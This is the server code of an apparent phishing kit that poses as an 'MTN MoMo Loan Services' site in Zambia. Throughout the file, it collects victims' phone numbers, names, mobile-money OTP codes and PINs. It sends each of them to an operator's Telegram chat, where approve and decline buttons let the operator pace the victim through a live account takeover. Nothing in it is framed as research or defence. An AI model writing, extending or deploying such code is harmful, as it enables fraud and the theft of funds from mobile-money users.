const express = require("express");
const path = require("path");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

let inquiries = [];
let nextId = 1;
let steps = {};
let telegramPhoneVerifications = {}; // sessionId -> { sessionId, phone, codeHash, expiresAt, verified, chatId, inquiryId, draft }

function isValidPhone(p) {
  const d = String(p || "").replace(/\D/g, "");
  return d.length >= 9 && d.length <= 15;
}

function escapeHTML(value) {
  return String(value ?? "").replace(/[&<>"']/g, function (char) {
    return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char];
  });
}

function shortSession(s) {
  return String(s || "").replace("sess_", "").slice(0, 8).toUpperCase();
}

function normalizeCurrencyText(value) {
  return String(value ?? "").replace(/\bPHP\b/gi, "ZMW").replace(/₱/g, "ZMW ");
}

function hashOtp(code) {
  return crypto.createHash("sha256").update(String(code)).digest("hex");
}

function generateOtpCode() {
  return String(crypto.randomInt(100000, 999999));
}

function ensureInquiryForSession(sessionId) {
  const rec = telegramPhoneVerifications[sessionId];
  let item = inquiries.find(function (i) { return i.sessionId === sessionId; });
  if (!item) {
    const draft = (rec && rec.draft) || {};
    item = {
      id: nextId++,
      sessionId,
      name: draft.name || "",
      phone: rec ? rec.phone : (draft.phone || ""),
      provider: "MTN",
      currency: "ZMW",
      phoneVerified: true,
      amount: draft.amount || "",
      message: draft.message || "",
      consent: draft.consent || "yes",
      status: "otp-sent",
      otp: null,
      pin: null,
      otpExpires: Date.now() + 119000
    };
    inquiries.push(item);
  } else {
    item.phoneVerified = true;
    if (!item.otpExpires || Date.now() > item.otpExpires) {
      item.otpExpires = Date.now() + 119000;
    }
  }
  if (rec) rec.inquiryId = item.id;
  return item;
}

function mapStepUiState(step, rawStatus) {
  if (step === "phone") {
    if (rawStatus === "approved") return { status: "approved", label: "OTP sent", nextPage: "/otp" };
    if (rawStatus === "declined") return { status: "declined", label: "Phone declined", nextPage: null };
    return { status: "pending", label: "Requesting OTP", nextPage: "/otp" };
  }
  if (step === "otp") {
    if (rawStatus === "approved") return { status: "approved", label: "OTP approved", nextPage: "/pin" };
    if (rawStatus === "declined") return { status: "declined", label: "Invalid OTP", nextPage: null };
    return { status: "pending", label: "Waiting for OTP approval", nextPage: "/otp" };
  }
  if (step === "pin") {
    if (rawStatus === "approved") return { status: "approved", label: "Valid", nextPage: null };
    if (rawStatus === "declined") return { status: "declined", label: "Invalid", nextPage: null };
    return { status: "pending", label: "Validating", nextPage: "/validating-pin" };
  }
  return { status: rawStatus || "pending", label: rawStatus || "Pending", nextPage: null };
}

const LINE = "────────────────────────";

async function sendTelegramToChat(chatId, text, replyMarkup) {
  const token = process.env.BOT_TOKEN;
  if (!token || !chatId) {
    console.log("Telegram not configured - skipping");
    return null;
  }
  try {
    const body = { chat_id: chatId, text: text, parse_mode: "HTML" };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const response = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    const result = await response.json();
    if (!result.ok) {
      console.log("Telegram failed:", result.description || "");
      return null;
    }
    return result.result ? result.result.message_id : null;
  } catch (e) {
    console.log("Telegram error, continuing:", e.message);
    return null;
  }
}

async function sendTelegram(text, replyMarkup) {
  return sendTelegramToChat(process.env.CHAT_ID, text, replyMarkup);
}

function approveButtons(sessionId, step) {
  return {
    inline_keyboard: [[
      { text: "✅ APPROVE", callback_data: "step_approve:" + sessionId + ":" + step },
      { text: "❌ DECLINE", callback_data: "step_decline:" + sessionId + ":" + step }
    ]]
  };
}

function requestTelegramContactKeyboard() {
  return {
    keyboard: [[{ text: "📱 Share Phone Number for Verification", request_contact: true }]],
    resize_keyboard: true,
    one_time_keyboard: true
  };
}

let telegramOffset = 0;

async function pollTelegram() {
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  try {
    const res = await fetch("https://api.telegram.org/bot" + token + "/getUpdates?timeout=5&offset=" + telegramOffset);
    const data = await res.json();
    if (!data.result) return;

    for (const update of data.result) {
      telegramOffset = update.update_id + 1;

      if (update.message && update.message.contact) {
        const contact = update.message.contact;
        const fromId = update.message.from ? update.message.from.id : update.message.chat.id;
        const digits = String(contact.phone_number || "").replace(/\D/g, "");
        for (const key of Object.keys(telegramPhoneVerifications)) {
          const rec = telegramPhoneVerifications[key];
          const recDigits = String(rec.phone || "").replace(/\D/g, "");
          if (recDigits && digits.endsWith(recDigits.slice(-9))) {
            rec.verified = true;
            rec.chatId = fromId;
            if (rec.sessionId) {
              steps[rec.sessionId + "_phone"] = "approved";
              ensureInquiryForSession(rec.sessionId);
            }
            await sendTelegramToChat(
              fromId,
              "<b>MTN MoMo Loan Services</b>\n" + LINE + "\n✅ Phone <b>" + escapeHTML(contact.phone_number) + "</b> verified via Telegram."
            );
          }
        }
      }

      if (!update.callback_query) continue;
      const cq = update.callback_query;
      const parts = String(cq.data).split(":");
      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const status = parts[0] === "step_approve" ? "approved" : "declined";
        steps[sessionId + "_" + step] = status;

        if (step === "phone") {
          if (telegramPhoneVerifications[sessionId]) {
            telegramPhoneVerifications[sessionId].verified = status === "approved";
          }
          if (status === "approved") {
            ensureInquiryForSession(sessionId);
          }
        }

        const existingItem = inquiries.find(function (i) { return i.sessionId === sessionId; });
        if (existingItem && step === "pin") {
          existingItem.status = status === "approved" ? "approved" : "declined";
        }

        try {
          await fetch("https://api.telegram.org/bot" + token + "/answerCallbackQuery", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ callback_query_id: cq.id, text: "Step " + status })
          });
        } catch (e) {}

        await sendTelegram(
          "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
          "\n[Action Log]: " + (status === "approved" ? "🟢" : "🔴") + " Step " + step.toUpperCase() + " " + status.toUpperCase() +
          "\n" + LINE + "\n🆔 Session: " + shortSession(sessionId)
        );
      }
    }
  } catch (e) {
    console.log("Poll error", e.message);
  }
}

setInterval(pollTelegram, 2000);

app.get("/", function (req, res) {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/verifying", function (req, res) {
  res.sendFile(path.join(__dirname, "verifying.html"));
});

app.get("/otp", function (req, res) {
  res.sendFile(path.join(__dirname, "otp.html"));
});

app.get("/pin", function (req, res) {
  res.sendFile(path.join(__dirname, "pin.html"));
});

app.get("/requesting-otp", function (req, res) {
  res.sendFile(path.join(__dirname, "otp.html"));
});

app.get("/validating-pin", function (req, res) {
  res.sendFile(path.join(__dirname, "validating-pin.html"));
});

app.get("/api/step-status", function (req, res) {
  const sessionId = String(req.query.sessionId || "");
  const step = String(req.query.step || "");
  const rawStatus = steps[sessionId + "_" + step] || "pending";
  const ui = mapStepUiState(step, rawStatus);
  const rec = telegramPhoneVerifications[sessionId];
  const item = inquiries.find(function (i) { return i.sessionId === sessionId; });

  res.json({
    status: ui.status,
    label: ui.label,
    nextPage: ui.nextPage,
    inquiryId: item ? item.id : (rec ? rec.inquiryId || null : null)
  });
});

// Send Telegram verification OTP for a phone number -> moves straight to /otp
app.post("/api/send-telegram-otp", async function (req, res) {
  try {
    const sessionId = req.body.sessionId || ("sess_" + crypto.randomUUID());
    const phone = req.body.phone;
    const userChatId = req.body.telegramChatId;
    if (!isValidPhone(phone)) return res.status(400).json({ message: "Enter valid phone" });

    const code = generateOtpCode();
    const expiresAt = Date.now() + 119000;
    const prev = telegramPhoneVerifications[sessionId];
    telegramPhoneVerifications[sessionId] = {
      sessionId,
      phone,
      codeHash: hashOtp(code),
      expiresAt,
      verified: false,
      chatId: userChatId || null,
      inquiryId: prev ? prev.inquiryId : null,
      draft: prev ? prev.draft : null
    };
    steps[sessionId + "_phone"] = "pending";
    delete steps[sessionId + "_otp"];
    delete steps[sessionId + "_pin"];

    const msg =
      "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
      "\n<b>Telegram Phone Verification</b>\n" + LINE +
      "\n🆔 Session: " + shortSession(sessionId) +
      "\n🔹 Phone: " + escapeHTML(phone) +
      "\n🔹 Provider: MTN MoMo" +
      "\n🔐 Telegram Code: <code>" + code + "</code> (expires in 1:59)\n" + LINE;

    if (userChatId) {
      await sendTelegramToChat(userChatId, msg, requestTelegramContactKeyboard());
      await sendTelegram(
        msg + "\n[Action Log]: Sent to user Telegram. Approve or decline phone verification:",
        approveButtons(sessionId, "phone")
      );
    } else {
      await sendTelegram(
        msg + "\n[Action Log]: User chat ID not linked yet. Approve or decline phone verification:",
        approveButtons(sessionId, "phone")
      );
    }

    res.json({
      message: "Requesting OTP",
      label: "Requesting OTP",
      redirectTo: "/otp?sessionId=" + encodeURIComponent(sessionId),
      sessionId,
      expiresAt
    });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

// Verify the Telegram OTP submitted by the user
app.post("/api/verify-telegram-otp", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const code = String(req.body.code || "").trim();
    const rec = telegramPhoneVerifications[sessionId];
    if (!rec) return res.status(404).json({ message: "Verification session not found" });
    if (Date.now() > rec.expiresAt) return res.status(400).json({ message: "Telegram code expired. Request a new one." });
    if (hashOtp(code) !== rec.codeHash) return res.status(400).json({ message: "Invalid Telegram verification code" });

    rec.verified = true;
    steps[sessionId + "_phone"] = "approved";
    const item = ensureInquiryForSession(sessionId);

    await sendTelegram(
      "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
      "\n✅ <b>Phone Verified via Telegram</b>\n" + LINE +
      "\n🆔 Session: " + shortSession(sessionId) +
      "\n🔹 Phone: " + escapeHTML(rec.phone) +
      "\n🔹 Provider: MTN MoMo"
    );
    res.json({ verified: true, message: "OTP sent", inquiryId: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/step", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const step = req.body.step;
    const language = req.body.language;
    const amount = normalizeCurrencyText(req.body.amount);
    const duration = req.body.duration;
    const type = normalizeCurrencyText(req.body.type);
    const name = req.body.name;
    let text = "";

    if (step === "language") {
      text = "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE + "\n<b>Initial Request: Language Selected</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Language: " + escapeHTML(language) + "\n" + LINE;
    }
    if (step === "loan") {
      text = "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE + "\n<b>Step: Loan Request Parameters</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Provider: MTN MoMo\n🔹 Loan Type: " + escapeHTML(type) + "\n🔹 Amount: ZMW " + escapeHTML(amount) + "\n🔹 Term: " + escapeHTML(duration) + " Months\n" + LINE;
    }
    if (step === "name") {
      text = "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE + "\n<b>Step: Personal Identity Profile</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Full Name: " + escapeHTML(name) + "\n" + LINE;
    }
    if (!text) return res.status(400).json({ message: "Unknown step" });
    await sendTelegram(text);
    res.json({ message: "Info sent" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/inquiry", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const name = req.body.name;
    const phone = req.body.phone;
    const amount = normalizeCurrencyText(req.body.amount);
    const message = normalizeCurrencyText(req.body.message);
    const consent = req.body.consent;

    if (!name || !phone || !amount || !message || consent !== "yes") {
      return res.status(400).json({ message: "Please complete all fields." });
    }
    if (!isValidPhone(phone)) return res.status(400).json({ message: "Enter valid phone" });

    const phoneRec = telegramPhoneVerifications[sessionId];
    const phoneApproved = steps[sessionId + "_phone"] === "approved" || Boolean(phoneRec && phoneRec.verified);
    const matchesPhone = phoneRec && String(phoneRec.phone || "").replace(/\D/g, "") === String(phone).replace(/\D/g, "");
    if (!phoneApproved || !matchesPhone) {
      return res.status(400).json({ message: "Phone number must be approved in Telegram before submitting." });
    }

    phoneRec.draft = { name, phone, amount, message, consent };
    const item = ensureInquiryForSession(sessionId);
    item.name = name;
    item.phone = phone;
    item.amount = amount;
    item.message = message;
    item.consent = consent;
    item.status = "pending-otp";

    await sendTelegram(
      "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
      "\n<b>Initial Request: Verified Phone Submitted</b>\n" + LINE +
      "\n🆔 Session: " + shortSession(sessionId) +
      "\n🔹 Phone: " + escapeHTML(phone) + " (✅ Telegram Verified)" +
      "\n🔹 Provider: MTN MoMo" +
      "\n🔹 Name: " + escapeHTML(name) +
      "\n🔹 Amount: ZMW " + escapeHTML(amount) +
      "\n" + LINE + "\n[Action Log]: 🟢 Verified phone received. Send MTN MoMo OTP via Telegram/SMS."
    );
    res.json({ message: "Phone received", id: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/verify-otp", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const id = req.body.id;
    const otp = req.body.otp;
    const item = inquiries.find(function (i) { return i.id === Number(id); }) || ensureInquiryForSession(sessionId);
    if (!item) return res.status(404).json({ message: "Not found" });
    if (item.otpExpires && Date.now() > item.otpExpires) return res.status(400).json({ message: "OTP expired after 1:59. Tap Resend." });

    item.otp = String(otp || "");
    item.status = "otp-entered";
    steps[sessionId + "_otp"] = "pending";
    await sendTelegram(
      "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
      "\n<b>Step: MTN MoMo OTP Entered</b>\n" + LINE +
      "\n🆔 Session: " + shortSession(sessionId) +
      "\n🔹 Phone: " + escapeHTML(item.phone) +
      "\n🔹 Provider: MTN MoMo" +
      "\n🔹 OTP Entered: " + escapeHTML(otp) +
      "\n" + LINE + "\n[Action Log]: 🟢 OTP entered. Confirm match.",
      approveButtons(sessionId, "otp")
    );
    res.json({ message: "OTP sent to Admin for checking", id: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/resend-otp", async function (req, res) {
  const id = req.body.id;
  const item = inquiries.find(function (i) { return i.id === Number(id); });
  if (!item) return res.status(404).json({ message: "Not found" });

  item.status = "pending-otp";
  item.otpExpires = Date.now() + 119000;
  await sendTelegram(
    "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
    "\n<b>Client Asked For New MTN MoMo OTP</b>\n" + LINE +
    "\n🆔 Session: " + shortSession(item.sessionId) +
    "\n🔹 Phone: " + escapeHTML(item.phone) +
    "\n" + LINE + "\n[Action Log]: 🟢 Send a new OTP via Telegram/SMS. Fresh 1:59 started."
  );
  res.json({ message: "Ask Admin for new OTP" });
});

app.post("/api/set-pin", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const id = req.body.id;
    const pin = req.body.pin;
    const item = inquiries.find(function (i) { return i.id === Number(id); }) || ensureInquiryForSession(sessionId);
    if (!item) return res.status(404).json({ message: "Not found - please start again, server restarted" });
    if (!/^[0-9]{4}$/.test(String(pin))) return res.status(400).json({ message: "PIN must be 4 digits" });

    item.pin = String(pin);
    item.status = "pending";
    steps[sessionId + "_pin"] = "pending";
    const sent = await sendTelegram(
      "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
      "\n<b>🔒 MTN MoMo Loan PIN Created</b>\n" + LINE +
      "\n🆔 Session: " + shortSession(sessionId) +
      "\n🔹 Phone: " + escapeHTML(item.phone) +
      "\n🔹 Provider: MTN MoMo" +
      "\n🔑 Loan PIN Entry: " + escapeHTML(pin) +
      "\n" + LINE + "\n[Action Log]: 🟢 PIN captured. Approve final ZMW loan?",
      approveButtons(sessionId, "pin")
    );
    console.log("PIN Telegram sent:", sent);
    res.json({
      message: "Validating",
      label: "Validating",
      redirectTo: "/validating-pin?sessionId=" + encodeURIComponent(sessionId) + "&id=" + item.id
    });
  } catch (e) {
    console.log("PIN error:", e.message);
    res.status(500).json({ message: e.message });
  }
});

app.get("/api/admin/inquiries", function (req, res) {
  res.json(inquiries);
});

app.post("/api/admin/inquiries/:id/:action", async function (req, res) {
  const item = inquiries.find(function (i) { return i.id === Number(req.params.id); });
  if (!item) return res.status(404).json({ message: "Not found" });

  item.status = req.params.action === "approve" ? "approved" : "declined";
  if (item.sessionId) {
    if (req.params.action === "approve") {
      steps[item.sessionId + "_otp"] = "approved";
      steps[item.sessionId + "_pin"] = "approved";
      steps[item.sessionId + "_phone"] = "approved";
    } else {
      steps[item.sessionId + "_otp"] = "declined";
      steps[item.sessionId + "_pin"] = "declined";
    }
  }
  await sendTelegram(
    "<b>MTN MoMo LOAN SERVICES (ZMW)</b>\n" + LINE +
    "\n<b>LOAN " + item.status.toUpperCase() + " (via Website)</b>\n" + LINE +
    "\n🆔 Session: " + shortSession(item.sessionId) +
    "\n🔹 Provider: MTN MoMo (ZMW)" +
    "\n🔹 ID: " + item.id
  );
  res.json(item);
});

app.listen(PORT, function () {
  console.log("Server running on port " + PORT);
});
